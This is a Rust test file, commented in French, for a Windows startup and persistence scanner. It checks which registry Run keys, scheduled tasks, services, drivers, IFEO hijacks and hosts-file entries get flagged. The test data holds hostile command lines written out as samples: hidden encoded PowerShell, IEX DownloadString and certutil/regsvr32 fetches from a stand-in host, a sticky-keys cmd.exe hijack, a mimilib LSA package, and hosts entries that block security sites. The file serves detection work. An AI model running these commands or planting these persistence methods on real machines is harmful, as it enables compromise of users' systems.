//! Pièges classiques (doivent sortir) et lignes légitimes qui leur ressemblent (non).
use offdiag::alert::{Level, assess, overall, random_name};
use offdiag::{Cat, Item};

fn item(cat: Cat, loc: &str, name: &str, cmd: &str, state: &str) -> Item {
    let target = hive::startup::command_target(&offdiag::normalize_image(cmd));
    Item { cat, location: loc.into(), name: name.into(), command: cmd.into(), target, target_ok: Some(true), state: state.into(), ..Default::default() }
}
fn lvl(i: &Item) -> Option<Level> {
    overall(&assess(i)).filter(|l| *l > Level::Info)
}

#[test]
fn pieges() {
    use Cat::*;
    let strong = [
        item(Tasks, "Tasks", "\\Maj", "powershell.exe -w hidden -enc SQBFAFgA", "activée"),
        item(Startup, "HKLM Run", "Upd", "powershell -NoP -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"", "actif"),
        item(Startup, "bob Run", "x", "mshta javascript:close()", "actif"),
        item(Startup, "bob Run", "x", "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"", "actif"),
        item(Startup, "bob Run", "x", "regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll", "actif"),
        item(Tasks, "Tasks", "\\a", "certutil -urlcache -f http://x/a a.exe", "activée"),
        item(Startup, "bob Run", "Svc", "C:\\Users\\bob\\AppData\\Roaming\\svchost.exe", "actif"),
        item(Startup, "HKLM Run", "Host", "C:\\Windows\\System32\\scvhost.exe", "actif"),
        item(Startup, "HKLM Run", "Host", "C:\\Windows\\expl0rer.exe", "actif"),
        item(Startup, "bob Run", "Doc", "C:\\Users\\bob\\Downloads\\facture.pdf.exe", "actif"),
        item(Startup, "bob Run", "Updater", "%APPDATA%\\Updater\\xqzvkt.exe -s", "actif"),
        item(Startup, "bob Run", "Updater", "%LOCALAPPDATA%\\a8f3k2d9x1\\run.exe", "actif"),
        item(Drivers, "SYSTEM\\ControlSet001\\Services\\d", "d", "\\??\\C:\\Users\\bob\\AppData\\Local\\Temp\\d.sys", "système"),
        item(Startup, "HKLM Winlogon", "Shell", "explorer.exe, C:\\ProgramData\\a.exe", "actif"),
        item(Startup, "HKLM Winlogon", "Userinit", "C:\\Windows\\system32\\userinit.exe,C:\\Windows\\x.exe,", "actif"),
        item(Hijacks, "IFEO", "sethc.exe", "C:\\Windows\\System32\\cmd.exe", "détourne le lancement"),
        item(Hijacks, "AppCertDlls", "x", "C:\\Windows\\System32\\x.dll", ""),
        item(Hijacks, "Lsa\\Security Packages", "mimilib", "mimilib.dll", ""),
        item(Network, "hosts", "update.microsoft.com", "0.0.0.0", "redirection"),
    ];
    for i in &strong {
        assert_eq!(lvl(i), Some(Level::Strong), "{} => {} : {:?}", i.name, i.command, assess(i));
    }
    let warn = [
        item(Hijacks, "IFEO", "notepad.exe", "C:\\Program Files\\Notepad++\\notepad++.exe", "détourne le lancement"),
        item(Hijacks, "Session Manager\\BootExecute", "BootExecute", "evilboot", "avant le chargement de Windows"),
        item(Network, "hosts", "www.banque.example", "203.0.113.7", "redirection"),
        item(Startup, "bob Run", "Truc", "C:\\Users\\bob\\AppData\\Local\\Truc\\truc.exe", "actif"),
        item(Startup, "HKLM Run", "s", "wscript.exe \"C:\\Users\\Public\\menage.vbs\"", "actif"),
    ];
    for i in &warn {
        assert!(lvl(i).is_some(), "{} => {} : {:?}", i.name, i.command, assess(i));
    }
}

#[test]
fn lignes_saines() {
    use Cat::*;
    for i in [
        item(Tasks, "Tasks", "\\Maj", "powershell.exe -ExecutionPolicy Bypass -File \"C:\\Program Files\\App\\maj.ps1\"", "activée"),
        item(Tasks, "Tasks", "\\Maj", "powershell.exe -ep bypass -NoProfile -File C:\\Windows\\maj.ps1", "activée"),
        item(Startup, "HKLM Winlogon", "Shell", "explorer.exe", "actif"),
        item(Startup, "HKLM Winlogon", "Userinit", "C:\\Windows\\system32\\userinit.exe,", "actif"),
        item(Startup, "bob Run", "OneDrive", "\"C:\\Users\\bob\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background", "actif"),
        item(Startup, "bob Run", "Discord", "C:\\Users\\bob\\AppData\\Local\\Discord\\Update.exe --processStart Discord.exe", "actif"),
        item(Startup, "bob Run", "Opera Stable", "\"C:\\Users\\bob\\AppData\\Local\\Programs\\Opera\\opera.exe\" --autostart", "actif"),
        item(Tasks, "Tasks", "\\Opera scheduled Autoupdate 1798307554", "C:\\Users\\bob\\AppData\\Local\\Programs\\Opera\\autoupdate\\opera_autoupdate.exe --scheduledtask $(Arg0)", "activée"),
        item(Startup, "bob RunOnce", "Delete Cached Update Binary", "C:\\WINDOWS\\system32\\cmd.exe /q /c del /q \"C:\\Users\\bob\\AppData\\Local\\x\\a.exe\"", "actif"),
        item(Services, "SYSTEM\\ControlSet001\\Services\\WinDefend", "WinDefend", "\"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26110.10-0\\MsMpEng.exe\"", "auto"),
        item(Drivers, "SYSTEM\\ControlSet001\\Services\\nvlddmkm", "nvlddmkm", "\\SystemRoot\\System32\\DriverStore\\FileRepository\\nv.inf\\nvlddmkm.sys", "manuel"),
        item(Tasks, "Tasks", "\\Mozilla\\Firefox Default Browser Agent 308046B0AF4A39CB", "\"C:\\Program Files\\Mozilla Firefox\\default-browser-agent.exe\" do-task", "activée"),
        item(Hijacks, "Session Manager\\BootExecute", "BootExecute", "autocheck autochk *", "valeur par défaut"),
        item(Network, "hosts", "pub.example", "0.0.0.0", "redirection"),
        item(Network, "hosts", "nas.local", "192.168.1.20", "redirection"),
        item(Network, "Tcpip\\NameServer", "global", "9.9.9.9,192.168.1.1", "DNS imposé"),
    ] {
        assert_eq!(lvl(&i), None, "{} => {} : {:?}", i.name, i.command, assess(&i));
    }
}

#[test]
fn noms_aleatoires() {
    for n in ["xqzvkt", "qwxzjkfp", "a8f3k2d9x1", "vbxqjzhr", "83749261"] {
        assert!(random_name(n), "{n}");
    }
    for n in ["chrome", "steamwebhelper", "discord", "rtkaudservice", "nvcontainer", "7zfm", "adobearm", "logioptionsplus", "jusched",
        "{9c485bf8-2fd3-4475-a4a5-07201f2c5e07}", "s-1-5-21-1-2-3-1001", "teamviewer", "everything", "qbittorrent", "vlc", "obs64"] {
        assert!(!random_name(n), "{n}");
    }
}

/// Les traces posées par `demo/adware-demo-install.cmd`, dans l'ordre du script.
#[test]
fn faux_adware() {
    use Cat::*;
    let traces = [
        (item(Startup, "bob Run", "qxvzkwpt", "\"C:\\Users\\bob\\AppData\\Local\\xkqvbzjw\\qxvzkwpt.exe\" /silent", "actif"), Some(Level::Strong)),
        (item(Startup, "HKLM Run", "Windows Update Helper", "powershell.exe -w hidden -enc ZQB4AGkAdAA=", "actif"), Some(Level::Strong)),
        (item(Startup, "HKLM Run", "Host Service", "C:\\ProgramData\\scvhost.exe", "actif"), Some(Level::Strong)),
        (item(Startup, "bob Démarrage", "Facture.lnk", "C:\\Users\\bob\\AppData\\Roaming\\facture.pdf.exe", "actif"), Some(Level::Strong)),
        (item(Services, "SYSTEM\\ControlSet001\\Services\\wkzqxvbj", "wkzqxvbj", "C:\\ProgramData\\wkzqxvbj\\svchost.exe -k netsvcs", "auto"), Some(Level::Strong)),
        (item(Tasks, "Tasks", "\\zqkvxjwp", "C:\\Users\\Public\\zqkvxjwp.exe", "activée"), Some(Level::Strong)),
        (item(Hijacks, "IFEO", "charmap.exe", "C:\\ProgramData\\scvhost.exe", "détourne le lancement"), Some(Level::Strong)),
        (item(Network, "hosts", "www.malwarebytes.com", "127.0.0.1", "redirection"), Some(Level::Strong)),
        (item(Network, "hosts", "www.virustotal.com", "0.0.0.0", "redirection"), Some(Level::Strong)),
        (item(Network, "hosts", "www.banque.example", "203.0.113.7", "redirection"), Some(Level::Warn)),
        (item(Network, "bob Internet Settings", "ProxyServer", "127.0.0.1:8899", "actif"), Some(Level::Warn)),
        (item(Network, "Tcpip\\NameServer", "(global)", "203.0.113.53", ""), Some(Level::Warn)),
        (item(Startup, "HKLM Run", "Demo Editor", "\"C:\\Program Files\\Demo Editor\\DemoEditor.exe\" /tray", "actif"), None),
    ];
    for (i, want) in &traces {
        assert_eq!(lvl(i), *want, "{} => {} : {:?}", i.name, i.command, assess(i));
    }
}

#[test]
fn composants_windows_10() {
    let std = |cat, name: &str, cmd: &str| offdiag::standard::is_standard(&item(cat, "", name, cmd, ""));
    // le nom du dossier DriverStore change d'une build à l'autre
    let drv = |h: &str| format!("\\SystemRoot\\System32\\DriverStore\\FileRepository\\basicdisplay.inf_amd64_{h}\\BasicDisplay.sys");
    assert!(std(Cat::Drivers, "BasicDisplay", &drv("19e58b6267591a82")));
    assert!(std(Cat::Drivers, "BasicDisplay", &drv("0123456789abcdef")));
    assert!(!std(Cat::Drivers, "BasicDisplay", "\\SystemRoot\\System32\\DriverStore\\FileRepository\\basicdisplay.inf_amd64_19e58b6267591a82\\autre.sys"));
    assert!(std(Cat::Services, "SgrmBroker", "%SystemRoot%\\system32\\SgrmBroker.exe"));
    // tâche de Windows 10 : la commande vide « cmd » d'origine passe, pas une commande changée
    let t = "\\Microsoft\\Windows\\TaskScheduler\\Regular Maintenance";
    assert!(std(Cat::Tasks, t, "cmd"));
    assert!(!std(Cat::Tasks, t, "cmd /c start C:\\Users\\x\\a.exe"));
}
